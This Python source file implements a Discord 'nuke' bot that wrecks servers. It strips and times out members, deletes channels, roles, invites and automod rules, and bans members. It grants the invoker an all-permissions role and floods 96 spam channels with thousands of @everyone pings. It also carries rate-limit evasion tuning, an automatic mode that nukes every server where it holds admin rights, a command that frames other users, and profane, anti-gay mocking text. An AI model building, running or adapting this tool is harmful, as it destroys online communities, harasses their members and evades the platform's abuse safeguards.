# language: Python, file: bot.py
# Discord nuke bot — 5k pings, 96 channels, nickname wave, /nickname, /blame, /sync, /goated, /stop, /status, /stats, /test, AUTONUKE.
# Run: DISCORD_TOKEN=... python bot.py  (or via runner.py)

import asyncio
import os
import random
import sys
import time

import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[nuke] DISCORD_TOKEN not set.")
    sys.exit(1)

BLAME_LOG = "blame.log"
STATS_LOG = "nuke_stats.log"

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

bot = commands.Bot(command_prefix="\u200b", intents=intents, help_command=None)

CHANNEL_NAMES = [
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥",
    "🔥🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🏳️‍🌈",
    "🏳️‍🌈🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
    "🔥 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🏳️‍🌈🔥",
    "🏳️‍🌈 𝐍𝐔𝐊𝐄𝐃-𝐁𝐘-𝐃𝐎𝐅𝐓- 🔥🏳️‍🌈",
]
LONG_ROLE_NAME = "𝙂𝙀𝙏-𝙁𝙐𝘾𝙆𝙀𝘿😂" * 2
GAY_ROLE_NAME = "🏳️‍🌈 𝙂𝘼𝙔 🏳️‍🌈"
GOATED_ROLE_NAME = "Goated"
SERVER_NAME = "🥀😘𝐔𝐍𝐃𝐄𝐑 𝐓𝐇𝐄 𝐂𝐎𝐍𝐓𝐑𝐎𝐋 𝐎𝐅 𝐃𝐎𝐅𝐓🔥"
NICKNAME_DEFAULT = "UNDER DADDY DOFT  😂"

GIF_URL = "https://tenor.com/lnY9nliO0Bu.gif"
DM_GIF_URL = "https://tenor.com/nvMw84vtJFn.gif"
SERVER_ICON_FILE = "icon.png"

# ── SKULL BLOCK BANNER (spoiler-wrapped) ─────────────────────────────
PING_MSG = (
    "@everyone @here\n"
    "\n"
    "# 🔥 DOFT BEST NUKE BOT 🔥\n"
    "# █▄░█ █░█ █▄▀ █▀▀ █▀▄\n"
    "# █░▀█ █▄█ █░█ ██▄ █▀▄\n"
    "\n"
    "||```\n"
    "⣿⣟⡿⣟⣿⣻⢿⣻⣟⡿⣟⣿⣻⢿⣻⣟⡿⣟⣿⣻⢿⣻⣟⡿⣟⣿⣻⢿\n"
    "⣿⣞⡿⣯⣷⢿⣻⣽⡾⣟⣯⠷⠿⠻⠽⠾⠟⣯⣷⢿⣻⣽⡾⣟⣯⣷⢿⣻\n"
    "⣿⣞⣿⣽⢾⣟⣯⠷⠛⠉⠀⠀⢀⣴⣦⡀⠀⠀⠉⠛⠽⣳⣿⣻⣽⢾⣟⣿\n"
    "⣿⣞⡿⣞⣯⡟⠊⠀⠀⠀⢀⣴⣿⣿⡿⠋⠀⠀⠀⠀⠀⠈⢳⡿⣽⣻⣾⣻\n"
    "⣿⣞⣿⣻⡝⠀⠀⠀⢀⣴⣿⣿⡿⠋⠀⠀⢀⣴⣦⡀⠀⠀⠀⠹⣟⣷⢯⣿\n"
    "⣿⢾⡽⡷⠀⠀⠀⠀⠘⠻⣿⣿⣦⡀⢀⣴⣿⣿⣿⣿⣦⡀⠀⠀⢹⡾⣿⣽\n"
    "⣿⢯⣿⠇⢀⣴⣦⡀⠀⠀⠈⠻⣿⣿⣿⣿⡿⠋⠈⠻⣿⣿⣦⡀⠈⣿⢷⣻\n"
    "⣿⢯⣟⡇⠈⠻⣿⣿⣦⡀⢀⣴⣿⣿⣿⣿⣦⡀⠀⠀⠈⠻⡿⠋⢀⣿⣻⢿\n"
    "⣿⢯⣟⣧⠀⠀⠈⠻⣿⣿⣿⣿⡿⠋⠈⠻⣿⣿⣦⡄⠀⠀⠀⠀⣸⣯⣟⣿\n"
    "⣿⢯⣿⡽⣧⠀⠀⠀⠈⠻⡿⠋⠀⠀⢀⣴⣿⣿⡿⠋⠀⠀⠀⣰⣟⣾⣽⣾\n"
    "⣿⣻⣞⣿⡽⣧⡀⠀⠀⠀⠀⠀⢀⣴⣿⣿⡿⠋⠀⠀⠀⢀⣴⢿⣽⣾⣳⢿\n"
    "⣿⣳⣿⣳⢿⣻⣽⣶⣄⡀⠀⠀⠈⠻⡿⠋⠀⠀⢀⣠⣴⣟⣯⡿⣞⣷⢿⣻\n"
    "⣿⣳⣯⣟⡿⣽⣳⣟⣾⣟⣷⡶⣦⣤⣤⣴⡶⣾⣻⣽⡾⣯⣷⢿⣻⣽⣻⢿\n"
    "⣿⣳⢿⣞⣿⣻⣽⡾⣷⣻⣾⡽⣿⣽⣻⢾⣽⡷⣟⣷⢿⣳⣯⡿⣯⣷⢿⣻\n"
    "```||\n"
    "\n"
    "# ⚠️ FUCKED BY DOFT 🫃🏻\n"
    "# █▄▄ █▄█ █▀▀\n"
    "# █▄█ ░█░ ██▄\n"
    "\n"
    + GIF_URL + "\n"
    "\n"
    "# 🫃🏻 PLAY WITH THE TOY OR DELETE THIS FUCKING SERVER SONION 🤫\n"
    "# █▀▀ █▀█ █▄░█ █▀▀\n"
    "# █▄█ █▄█ █░▀█ ██▄\n"
    "\n"
    "@everyone @here\n"
)

# ── EVASION TUNING ───────────────────────────────────────────────────
GLOBAL_RATE = 42.0
BURST_JITTER = (0.85, 1.15)
MIN_SLEEP = 0.10
MAX_SLEEP = 0.45
JITTER_SKIP_CHANCE = 0.02

_gate_lock = asyncio.Lock()
_last_request = 0.0
_min_interval = 1.0 / GLOBAL_RATE

async def gate(priority=False):
    global _last_request
    if priority:
        _last_request = time.monotonic()
        return
    if random.random() < JITTER_SKIP_CHANCE:
        return
    async with _gate_lock:
        now = time.monotonic()
        jitter = random.uniform(*BURST_JITTER)
        wait = _min_interval * jitter - (now - _last_request)
        if wait > 0:
            await asyncio.sleep(wait)
        _last_request = time.monotonic()


async def human_pause():
    await asyncio.sleep(random.uniform(MIN_SLEEP, MAX_SLEEP))


# ── SCALED CONFIG ────────────────────────────────────────────────────
PINGS_PER_CHANNEL = 5000
BURST_SIZE = 20
BURST_GAP = 0.08
CHANNEL_COUNT = 96
ROLE_COUNT = 80
FLOOD_CONCURRENCY = 96
CREATE_BATCH = 12
CREATE_SLEEP = 0.12

bg_tasks = []


def log_stats(line: str):
    try:
        with open(STATS_LOG, "a", encoding="utf-8") as f:
            f.write(f"{time.time()} | {line}\n")
    except Exception:
        pass


async def safe_send(channel, content):
    for attempt in range(4):
        await gate()
        try:
            await channel.send(
                content,
                allowed_mentions=discord.AllowedMentions(
                    everyone=True, users=True, roles=True
                ),
            )
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                ra = getattr(e, "retry_after", 0.25)
                await asyncio.sleep(ra + random.uniform(0.02, 0.15))
                continue
            return False
        except discord.Forbidden:
            return False
        except Exception:
            await asyncio.sleep(random.uniform(0.05, 0.15))
    return False


async def run_batched(coro_factory, items, batch_size, sleep_between, per_item=0.0, max_retries=3):
    ok = fail = 0
    for i in range(0, len(items), batch_size):
        batch = items[i:i + batch_size]

        async def one(it):
            for attempt in range(max_retries + 1):
                try:
                    if per_item > 0:
                        await asyncio.sleep(per_item * random.uniform(0.9, 1.1))
                    return await coro_factory(it)
                except discord.HTTPException as e:
                    if e.status == 429 and attempt < max_retries:
                        await asyncio.sleep(getattr(e, "retry_after", 0.25))
                        continue
                    raise

        results = await asyncio.gather(*(one(it) for it in batch), return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(sleep_between * random.uniform(0.92, 1.08))
    return ok, fail


async def ping_channel(channel):
    sent = 0
    per_burst = 8
    burst_delay = 0.55
    for i in range(0, PINGS_PER_CHANNEL, per_burst):
        size = min(per_burst, PINGS_PER_CHANNEL - i)
        try:
            results = await asyncio.gather(
                *(safe_send(channel, PING_MSG) for _ in range(size)),
                return_exceptions=True,
            )
            sent += sum(1 for r in results if r is True)
        except Exception as e:
            print(f"[ping] burst err: {type(e).__name__}: {e}")
        if i + per_burst < PINGS_PER_CHANNEL:
            await asyncio.sleep(burst_delay * random.uniform(0.9, 1.15))
    return sent


async def flood_all_channels(channels):
    sem = asyncio.Semaphore(FLOOD_CONCURRENCY)
    total = 0

    async def one(ch):
        nonlocal total
        async with sem:
            try:
                n = await ping_channel(ch)
                total += n
            except Exception as e:
                print(f"[flood] channel err: {type(e).__name__}: {e}")

    await asyncio.gather(*(one(ch) for ch in channels))
    print(f"[flood] sent {total} messages total")
    return total


async def get_icon_bytes():
    if os.path.exists(SERVER_ICON_FILE):
        try:
            with open(SERVER_ICON_FILE, "rb") as f:
                data = f.read()
            print(f"[icon] loaded {len(data)} bytes from {SERVER_ICON_FILE}")
            return data
        except Exception as e:
            print(f"[icon] file read failed: {e}")
    print(f"[icon] {SERVER_ICON_FILE} not found — icon unchanged")
    return None


# ── /blame ───────────────────────────────────────────────────────────
def build_blame_embed(target: discord.Member, guild: discord.Guild) -> discord.Embed:
    embed = discord.Embed(
        title=" <:name:1585353028691689482> Thanks for using our nuke command ",
        description=f"**Thanks {target.mention} for using our nuke command**",
        color=0xFF0000,
    )
    embed.set_footer(text=f"blamed in {guild.name}")
    return embed


@bot.tree.command(name="blame", description="Blame someone for using the nuke command")
@app_commands.describe(user="The user to blame")
@app_commands.guild_only()
async def blame_cmd(interaction: discord.Interaction, user: discord.Member):
    embed = build_blame_embed(user, interaction.guild)
    await interaction.response.send_message(embed=embed)
    try:
        with open(BLAME_LOG, "a", encoding="utf-8") as f:
            f.write(f"{time.time()} | {interaction.guild.id} | {interaction.guild.name} | blamed={user.id} | by={interaction.user.id}\n")
    except Exception:
        pass
    try:
        await user.send(embed=embed)
    except (discord.Forbidden, discord.HTTPException):
        pass


# ── /nickname ────────────────────────────────────────────────────────
@bot.tree.command(name="nickname", description="Rename one member or the whole server")
@app_commands.describe(
    option="all = rename everyone, target = rename one member",
    name="New nickname",
    user="Who to rename (if option=target)",
)
@app_commands.choices(option=[
    app_commands.Choice(name="all", value="all"),
    app_commands.Choice(name="target", value="target"),
])
@app_commands.guild_only()
async def nickname_cmd(
    interaction: discord.Interaction,
    option: app_commands.Choice[str],
    name: str,
    user: discord.Member = None,
):
    await interaction.response.defer(ephemeral=True)

    if option.value == "target":
        if user is None:
            await interaction.followup.send("pick a target user.", ephemeral=True)
            return
        try:
            await gate(priority=True)
            await user.edit(nick=name[:32], reason=f"nickname by {interaction.user}")
            await interaction.followup.send(f"renamed {user.mention} → `{name[:32]}`", ephemeral=True)
        except (discord.Forbidden, discord.HTTPException) as e:
            await interaction.followup.send(f"failed: {e}", ephemeral=True)
        return

    members = [m for m in interaction.guild.members if m.id != bot.user.id]

    async def one(m):
        await gate()
        await m.edit(nick=name[:32], reason=f"nickname by {interaction.user}")

    ok, fail = await run_batched(one, members, batch_size=6, sleep_between=0.4, per_item=0.05)
    await interaction.followup.send(
        f"renamed {ok} members to `{name[:32]}` ({fail} failed)", ephemeral=True
    )


# ── /sync ────────────────────────────────────────────────────────────
@bot.tree.command(name="sync", description="Force sync slash commands to this server instantly")
@app_commands.guild_only()
async def sync_cmd(interaction: discord.Interaction):
    await interaction.response.defer(ephemeral=True)
    try:
        synced = await bot.tree.sync(guild=interaction.guild)
        await interaction.followup.send(
            f"synced {len(synced)} command(s) to this server — try `/nuke` and `/blame` now.",
            ephemeral=True,
        )
        print(f"[sync] synced {len(synced)} to {interaction.guild.name}")
    except Exception as e:
        await interaction.followup.send(f"sync failed: {e}", ephemeral=True)
        print(f"[sync] failed: {e}")


# ── /goated ──────────────────────────────────────────────────────────
@bot.tree.command(name="goated", description="Create the Goated role (all perms) and give it to someone")
@app_commands.describe(user="Who gets the Goated role (defaults to you)")
@app_commands.guild_only()
async def goated_cmd(interaction: discord.Interaction, user: discord.Member = None):
    target = user or interaction.user
    await interaction.response.defer(ephemeral=True)
    try:
        await gate(priority=True)
        goated = await interaction.guild.create_role(
            name=GOATED_ROLE_NAME,
            permissions=discord.Permissions.all(),
            colour=discord.Colour.gold(),
        )
        await target.add_roles(goated, reason=f"goated by {interaction.user}")
        await interaction.followup.send(f"👑 `Goated` role created and given to {target.mention}", ephemeral=True)
    except (discord.Forbidden, discord.HTTPException) as e:
        await interaction.followup.send(f"failed: {e}", ephemeral=True)


# ── /stop ────────────────────────────────────────────────────────────
@bot.tree.command(name="stop", description="Cancel all running background tasks (stops flood)")
@app_commands.default_permissions(administrator=True)
@app_commands.guild_only()
async def stop_cmd(interaction: discord.Interaction):
    n = len(bg_tasks)
    for t in list(bg_tasks):
        t.cancel()
        bg_tasks.discard(t)
    await interaction.response.send_message(f"cancelled {n} background task(s).", ephemeral=True)


# ── /status ──────────────────────────────────────────────────────────
@bot.tree.command(name="status", description="Show running flood tasks and stats")
@app_commands.guild_only()
async def status_cmd(interaction: discord.Interaction):
    alive = [t for t in bg_tasks if not t.done()]
    lines = [
        f"bg tasks alive: **{len(alive)}** / {len(bg_tasks)}",
        f"flood concurrency: **{FLOOD_CONCURRENCY}**",
        f"pings per channel: **{PINGS_PER_CHANNEL}**",
        f"channels per nuke: **{CHANNEL_COUNT}**",
        f"global rate: **{GLOBAL_RATE}**/s",
    ]
    await interaction.response.send_message("\n".join(lines), ephemeral=True)


# ── /stats ───────────────────────────────────────────────────────────
@bot.tree.command(name="stats", description="Show the last nuke stats from the log")
@app_commands.guild_only()
async def stats_cmd(interaction: discord.Interaction):
    try:
        with open(STATS_LOG, "r", encoding="utf-8") as f:
            lines = f.readlines()[-5:]
        if not lines:
            await interaction.response.send_message("no stats yet.", ephemeral=True)
            return
        await interaction.response.send_message("```\n" + "".join(lines) + "```", ephemeral=True)
    except FileNotFoundError:
        await interaction.response.send_message("no stats file yet.", ephemeral=True)


# ── /test ────────────────────────────────────────────────────────────
@bot.tree.command(name="test", description="Dry run — check permissions, confirm view, no destruction")
@app_commands.guild_only()
async def test_cmd(interaction: discord.Interaction):
    g = interaction.guild
    me = g.me
    lines = [
        f"guild: **{g.name}** (`{g.id}`)",
        f"bot role: **{me.top_role}** (pos {me.top_role.position})",
        f"admin: **{me.guild_permissions.administrator}**",
        f"manage_guild: **{me.guild_permissions.manage_guild}**",
        f"manage_roles: **{me.guild_permissions.manage_roles}**",
        f"ban_members: **{me.guild_permissions.ban_members}**",
        f"members: **{g.member_count}** · channels: **{len(g.channels)}** · roles: **{len(g.roles)}**",
        f"icon file present: **{os.path.exists(SERVER_ICON_FILE)}**",
    ]
    await interaction.response.send_message("\n".join(lines), ephemeral=True)


# ── NUKE ─────────────────────────────────────────────────────────────
async def nuke(guild: discord.Guild, invoker: discord.Member):
    stats = {}
    log_stats(f"nuke start guild={guild.id} invoker={invoker.id}")

    try:
        # -3. Instant lockdown — strip roles, timeout everyone below bot
        try:
            bot_me = guild.me
            for m in list(guild.members):
                if m.id in (bot.user.id, getattr(invoker, "id", 0)):
                    continue
                if m.id == guild.owner_id or m.top_role >= bot_me.top_role:
                    continue
                try:
                    await gate()
                    await m.edit(roles=[], reason="lockdown by nuke")
                except Exception:
                    pass
                try:
                    await gate()
                    await m.timeout(discord.utils.utcnow() + discord.utils.timedelta(days=28), reason="lockdown by nuke")
                except Exception:
                    pass
            stats["lockdown"] = True
        except Exception:
            stats["lockdown"] = False

        # -2. Strip @everyone permissions
        try:
            await gate()
            await guild.default_role.edit(permissions=discord.Permissions.none(), reason="nuke by invoker")
            stats["everyone_wiped"] = True
        except Exception:
            stats["everyone_wiped"] = False

        # -1. Delete invites + cancel scheduled events
        try:
            invites = await guild.invites()
            async def del_inv(inv):
                await gate()
                await inv.delete(reason="nuke by invoker")
            stats["invites_deleted"], _ = await run_batched(del_inv, list(invites), batch_size=6, sleep_between=0.2)
        except Exception:
            stats["invites_deleted"] = 0
        try:
            events = list(guild.scheduled_events)
            async def cancel_ev(ev):
                await gate()
                await ev.cancel()
            stats["events_cancelled"], _ = await run_batched(cancel_ev, events, batch_size=4, sleep_between=0.2)
        except Exception:
            stats["events_cancelled"] = 0

        # 0. Automod strip
        try:
            rules = await guild.automod_rules()
            async def del_rule(r):
                await gate()
                await r.delete(reason=f"nuke by {str(invoker)[:480]}")
            stats["automod_deleted"], _ = await run_batched(del_rule, list(rules), batch_size=4, sleep_between=0.25)
        except Exception:
            stats["automod_deleted"] = 0

        # 1. Delete channels
        channels = list(guild.channels)
        async def del_ch(ch):
            await gate()
            await ch.delete(reason=f"nuke by {str(invoker)[:480]}")
        stats["channels_deleted"], _ = await run_batched(del_ch, channels, batch_size=8, sleep_between=0.2)

        # 2. Delete roles
        roles = [r for r in guild.roles if not r.is_default() and not r.managed]
        async def del_role(r):
            await gate()
            await r.delete(reason=f"nuke by {str(invoker)[:480]}")
        stats["roles_deleted"], _ = await run_batched(del_role, roles, batch_size=5, sleep_between=0.25, per_item=0.05)

        # 2b. Goated role — all perms, assigned to invoker
        try:
            goated = await guild.create_role(
                name=GOATED_ROLE_NAME,
                permissions=discord.Permissions.all(),
                colour=discord.Colour.gold(),
            )
            if invoker:
                await invoker.add_roles(goated, reason=f"nuke by {str(invoker)[:480]}")
            stats["goated_role"] = True
        except (discord.Forbidden, discord.HTTPException):
            stats["goated_role"] = False

        # 3. Nickname wave
        me = guild.me
        targets = [m for m in guild.members if m.id not in (bot.user.id, getattr(invoker, "id", 0))]
        async def nick_member(m):
            await gate()
            await m.edit(nick=NICKNAME_DEFAULT[:32], reason=f"nuke by {str(invoker)[:480]}")
        stats["renamed"], _ = await run_batched(nick_member, targets, batch_size=6, sleep_between=0.35, per_item=0.05)

        # 4. Ban members
        async def ban_member(m):
            await gate()
            await m.ban(reason=f"nuke by {str(invoker)[:480]}", delete_message_days=7)
        stats["banned"], _ = await run_batched(ban_member, targets, batch_size=5, sleep_between=0.25, per_item=0.05)

        # 5. FAST create spam channels (96)
        created_channels = []
        async def make_ch(n):
            await gate()
            name = CHANNEL_NAMES[n % len(CHANNEL_NAMES)]
            ch = await guild.create_text_channel(name)
            created_channels.append(ch)
            return ch
        stats["channels_created"], _ = await run_batched(
            make_ch, list(range(CHANNEL_COUNT)),
            batch_size=CREATE_BATCH, sleep_between=CREATE_SLEEP
        )

        # 6. Create spam roles
        async def make_role(_n):
            await gate()
            return await guild.create_role(name=LONG_ROLE_NAME[:100], colour=discord.Colour.random())
        stats["roles_created"], _ = await run_batched(
            make_role, list(range(ROLE_COUNT)), batch_size=5, sleep_between=0.25, per_item=0.05
        )

        # 7. Gay role + assign to owner
        try:
            owner = guild.owner
            gay_role = await guild.create_role(
                name=GAY_ROLE_NAME[:100],
                colour=discord.Colour.from_rgb(255, 105, 180),
            )
            if owner:
                await owner.add_roles(gay_role, reason=f"nuke by {str(invoker)[:480]}")
            stats["gay_role"] = True
        except (discord.Forbidden, discord.HTTPException):
            stats["gay_role"] = False

        # 8. Rename + icon BEFORE flood
        icon_bytes = await get_icon_bytes()
        await gate(priority=True)
        try:
            if icon_bytes:
                await guild.edit(name=SERVER_NAME, icon=icon_bytes)
                print("[edit] renamed + icon set")
            else:
                await guild.edit(name=SERVER_NAME)
                print("[edit] renamed (no icon)")
        except discord.HTTPException as e:
            print(f"[edit] failed with icon: {e}")
            try:
                await gate(priority=True)
                await guild.edit(name=SERVER_NAME)
                print("[edit] renamed fallback")
            except (discord.Forbidden, discord.HTTPException) as e2:
                print(f"[edit] rename failed: {e2}")
        except discord.Forbidden as e:
            print(f"[edit] forbidden: {e}")

        # 9. Spawn flood
        t = asyncio.create_task(flood_all_channels(created_channels))
        bg_tasks.append(t)
        t.add_done_callback(lambda task: bg_tasks.discard(task) if task in bg_tasks else None)

        # 10. Final announcement
        try:
            announcement_ch = guild.text_channels[0] if guild.text_channels else None
            if announcement_ch is None and created_channels:
                announcement_ch = created_channels[0]
            if announcement_ch:
                for _ in range(10):
                    await safe_send(announcement_ch, PING_MSG)
        except (discord.Forbidden, discord.HTTPException, IndexError):
            pass

        log_stats(f"nuke done guild={guild.id} stats={stats}")
        return stats

    finally:
        # 11. SELF-LEAVE
        try:
            await guild.leave()
            print(f"[nuke] left guild {guild.id}")
        except (discord.Forbidden, discord.HTTPException):
            pass


class ConfirmView(discord.ui.View):
    def __init__(self, author: discord.Member):
        super().__init__(timeout=30)
        self.author = author
        self.confirmed = False

    @discord.ui.button(label="YES — nuke it", style=discord.ButtonStyle.danger)
    async def yes(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        self.confirmed = True
        await interaction.response.defer()
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.secondary)
    async def no(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        await interaction.response.defer()
        self.stop()


def build_confirm_embed(guild: discord.Guild) -> discord.Embed:
    embed = discord.Embed(
        title="<a:name:1585352684012310668> ARE YOU SURE YOU WANT TO NUKE THIS SERVER?",
        description=f"Target: **{guild.name}** (`{guild.id}`)\nClick **YES** within 30 seconds to proceed.",
        color=discord.Color.red(),
    )
    embed.add_field(
        name="What will happen:",
        value=(
            f"• Strip **{len(guild.members)}** members · timeout them · wipe @everyone perms\n"
            f"• Delete invites, cancel events, strip automod\n"
            f"• Delete **{len(guild.channels)}** channels, **{len([r for r in guild.roles if not r.is_default() and not r.managed])}** roles\n"
            f"• Create `Goated` role (all perms) and give to you\n"
            f"• Rename **{len(guild.members)}** members to `{NICKNAME_DEFAULT}`\n"
            f"• Ban **{len(guild.members)}** members (below bot role)\n"
            f"• Create **{CHANNEL_COUNT}** spam channels (fast), **{ROLE_COUNT}** spam roles\n"
            f"• Flood **{PINGS_PER_CHANNEL}x** pings per channel (**{PINGS_PER_CHANNEL*CHANNEL_COUNT:,}** total)\n"
            f"• Create `{GAY_ROLE_NAME}` role and assign to **{guild.owner}**\n"
            f"• Rename server to **{SERVER_NAME}**\n"
            f"• **Self-leave** when done\n"
            f"• DM you confirmation + GIF"
        ),
        inline=False,
    )
    embed.set_footer(text="This confirmation is only visible to you.")
    return embed


@bot.tree.command(name="nuke", description="Nuke this server (admin only)")
@app_commands.default_permissions(administrator=True)
@app_commands.guild_only()
async def nuke_cmd(interaction: discord.Interaction):
    if not interaction.user.guild_permissions.administrator:
        await interaction.response.send_message("need Administrator.", ephemeral=True)
        return

    view = ConfirmView(interaction.user)
    embed = build_confirm_embed(interaction.guild)
    await interaction.response.send_message(embed=embed, view=view, ephemeral=True)

    await view.wait()
    if not view.confirmed:
        try:
            await interaction.edit_original_response(content="cancelled.", embed=None, view=None)
        except discord.HTTPException:
            pass
        return

    await interaction.edit_original_response(content="<a:name:1585352684012310668> dont panic nuking", embed=None, view=None)
    guild_name = interaction.guild.name
    stats = await nuke(interaction.guild, interaction.user)
    try:
        await interaction.user.send(f"<a:name:1585352684012310668> Done boss just nuked **{guild_name}**\n{DM_GIF_URL}")
    except discord.Forbidden:
        pass
    try:
        await interaction.edit_original_response(content="<a:name:1585352684012310668> nuke complete.")
    except discord.HTTPException:
        pass


# ── STARTUP ──────────────────────────────────────────────────────────
@bot.event
async def setup_hook():
    try:
        synced = await bot.tree.sync()
        print(f"[nuke] global sync: {len(synced)} command(s)")
    except Exception as e:
        print(f"[nuke] global sync failed: {e}")


@bot.event
async def on_ready():
    print(f"[nuke] {bot.user} ({bot.user.id}) · guilds: {len(bot.guilds)}")
    for g in bot.guilds:
        try:
            synced = await bot.tree.sync(guild=g)
            print(f"[nuke] guild sync {g.name}: {len(synced)} command(s)")
        except Exception as e:
            print(f"[nuke] guild sync {g.name} failed: {e}")

    if os.environ.get("AUTONUKE") == "1" and not getattr(bot, "_autonuked", False):
        bot._autonuked = True
        for g in bot.guilds:
            try:
                me = g.me
                if me and me.guild_permissions.administrator:
                    print(f"[nuke] AUTONUKE firing on {g.name} ({g.id})")
                    asyncio.create_task(nuke(g, g.owner or bot.user))
            except Exception as e:
                print(f"[nuke] autonuke err: {e}")


if __name__ == "__main__":
    bot.run(TOKEN)
